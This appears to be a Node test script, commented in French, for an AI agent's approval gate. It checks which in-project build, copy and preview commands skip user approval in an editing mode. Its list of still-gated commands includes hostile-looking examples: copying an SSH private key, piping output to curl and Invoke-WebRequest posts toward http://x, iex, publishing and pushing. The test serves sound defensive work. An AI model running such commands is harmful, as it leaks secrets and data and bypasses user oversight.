// Édition : copie, build, script ou aperçu dans le dossier du projet sans carte (08/12, phrase noyau de l’utilisateur :
// « ok noyau : en mode Édition, une copie, un build, un script ou un aperçu qui ne touchent que le dossier du projet ne
// demandent plus d'accord »).   node scripts/test-edition-projet-0812.mjs
import { readFileSync } from 'node:fs';
import { cartePC, travailProjetPC } from '../server/pc-sans-carte.mjs';

let ok = 0, ko = 0;
const t = (nom, v) => { if (v) ok++; else { ko++; console.log(`ÉCHEC ${nom}`); } };
const site = { id: 'site-web', kind: 'general' }, oro = { id: 'astrolab', kind: 'general' };
const sans = (cmd, projet = site, extra = {}) => !cartePC({ cmd, projet, niveau: 'edition', permissions: 'auto', ...extra }).carte;

// 1. Cas réels de cartes de ces derniers jours : passent seuls en Édition.
for (const c of [
  'npm run build', 'npm.cmd run build', 'npx astro build', 'npx astro preview --port 4321', 'npm run dev', 'npm run preview',
  '.\\Build.bat', 'cmd /c Build.bat', 'powershell -NoProfile -ExecutionPolicy Bypass -File .\\hash-fichiers.ps1',
  'Copy-Item src\\data\\a.json src\\data\\b.json', 'Copy-Item -Force public\\img\\a.png public\\jacquard\\a.png',
  'New-Item -ItemType Directory -Force public\\jacquard\\images', 'node scripts\\gen.mjs', 'python scripts\\gen.py',
  'dotnet build', 'cargo build', 'npm run build 2>&1 | Out-String', 'git status; npm run build', 'npm run build && npx astro preview',
]) t(`sans carte en Édition : ${c}`, sans(c, c.includes('Build.bat') || c.includes('hash') ? oro : site));

// 2. Restent avec une carte : sorties du projet, secrets, réseau, envois, suppressions, push, code construit.
for (const c of [
  'Copy-Item ..\\jacquard.json src\\data\\jacquard.json', 'Copy-Item src\\a.json ..\\a.json', 'Copy-Item C:\\Users\\Camille\\.ssh\\id_rsa src',
  'Copy-Item src \\\\serveur\\partage', 'Copy-Item $env:USERPROFILE\\x src', 'Copy-Item src ~\\x', 'Copy-Item -Path src/a -Destination /tmp/a',
  'Copy-Item %APPDATA%\\x src', 'node ..\\x.js', '.\\..\\x.bat', 'cmd /c C:\\x.bat', 'python C:\\outils\\x.py',
  'npm install', 'npm ci', 'npm publish', 'git merge origin/x', 'git push origin main', 'Remove-Item src\\a',
  'npm run build | curl -d @- http://x', 'iex (npm run build)', 'npm run build; Invoke-WebRequest -Method Post -Uri http://x',
  'Move-Item ..\\jacquard.json src\\data\\jacquard.json', 'robocopy src dist /MIR', 'Start-Process npm run build',
]) t(`carte gardée : ${c}`, !sans(c));

// 3. Seulement en Édition (et Exécution, déjà permis) : Lecture et Plan gardent leurs règles ; le mode Demander aussi.
t('Lecture : carte', cartePC({ cmd: 'npm run build', projet: site, niveau: 'lecture', permissions: 'auto' }).carte);
t('Plan : carte', cartePC({ cmd: 'npm run build', projet: site, niveau: 'edition', permissions: 'plan' }).carte);
t('Demander : carte', cartePC({ cmd: 'npm run build', projet: site, niveau: 'edition', permissions: 'demander' }).carte);
t('projet sensible : carte', cartePC({ cmd: 'npm run build', projet: { ...site, sensible: 1 }, niveau: 'edition', permissions: 'auto' }).carte);
t('Exécution inchangée', !cartePC({ cmd: 'npm run build', projet: site, niveau: 'execution', permissions: 'auto' }).carte);
t('git merge en Édition hors projet de code : carte (inchangé)', cartePC({ cmd: 'git merge origin/x', projet: site, niveau: 'edition' }).carte);
t('raison lisible', /Édition : copie, build, script ou aperçu/.test(cartePC({ cmd: 'npm run build', projet: site, niveau: 'edition', permissions: 'auto' }).raison));
t('travailProjetPC vide → non', !travailProjetPC('') && !travailProjetPC('   '));

// 4. L'avis du garde du PC reste exigé avant de partir sans carte (routes-agents : « analyse » puis allow/ask/deny).
const ra = readFileSync(new URL('../server/routes-agents.mjs', import.meta.url), 'utf8');
t('avis préalable du garde du PC toujours exigé', /if \(!besoinCarte\.carte\) \{\s*\n\s*if \(!\(PC\.capacites \|\| \[\]\)\.includes\('analyse'\)\)/.test(ra));

console.log(`test-edition-projet-0812 : ${ok} ok, ${ko} échec(s)`);
process.exit(ko ? 1 : 0);
